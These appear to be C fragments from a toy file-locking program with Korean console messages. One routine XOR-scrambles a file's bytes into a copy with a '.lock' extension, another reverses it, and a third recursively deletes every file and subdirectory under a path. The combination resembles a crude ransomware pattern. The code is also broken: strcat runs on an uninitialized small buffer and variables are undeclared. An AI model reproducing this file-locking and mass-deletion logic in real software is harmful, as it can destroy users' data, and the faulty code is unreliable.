* Encryption

            FileCreate=fopen(Type,"rb");
            FILE * CreateFile;
            char NameType[27];
            char s[]=".lock";
            
            strcat(NameType, Type);
            strcat(NameType, s);
            CreateFile=fopen(NameType,"wb");
             while ((File = fgetc(FileCreate)) != EOF )
            {
                File^=13;
                printf(",");
                fputc(File, CreateFile);
            }
            fclose(CreateFile);
                printf("\n종료합니다\n");
                break;

* Decryption

             for(;;){
             DeCodFileCreate=fopen(DeType,"rb");
             FILE * DeCodCreateFile;
           
             DeCodCreateFile=fopen(DeCodNameType,"wb");
             while ((File = fgetc(DeCodFileCreate)) != EOF )
            {
                File^=13;
                printf(",");
                fputc(File, DeCodCreateFile);
            }
            fclose(DeCodCreateFile);
                printf("\n종료합니다\n");
                break;

* Remove directory

        while((file = readdir(dir_ptr)) != NULL) {
            if(strcmp(file->d_name, ".") == 0 || strcmp(file->d_name, "..") == 0) {
                continue;
            }
            sprintf(filename, "%s/%s", path, file->d_name);
            if(lstat(filename, &buf) == -1) {
                continue;
            }
            if(S_ISDIR(buf.st_mode)) { 
                if(rmdirs(filename, is_error_stop) == -1 && is_error_stop) {
                    return -1;
                }
            } else if(S_ISREG(buf.st_mode) || S_ISLNK(buf.st_mode)) { 
                if(unlink(filename) == -1 && is_error_stop) {
                    return -1;
                }
            }
        }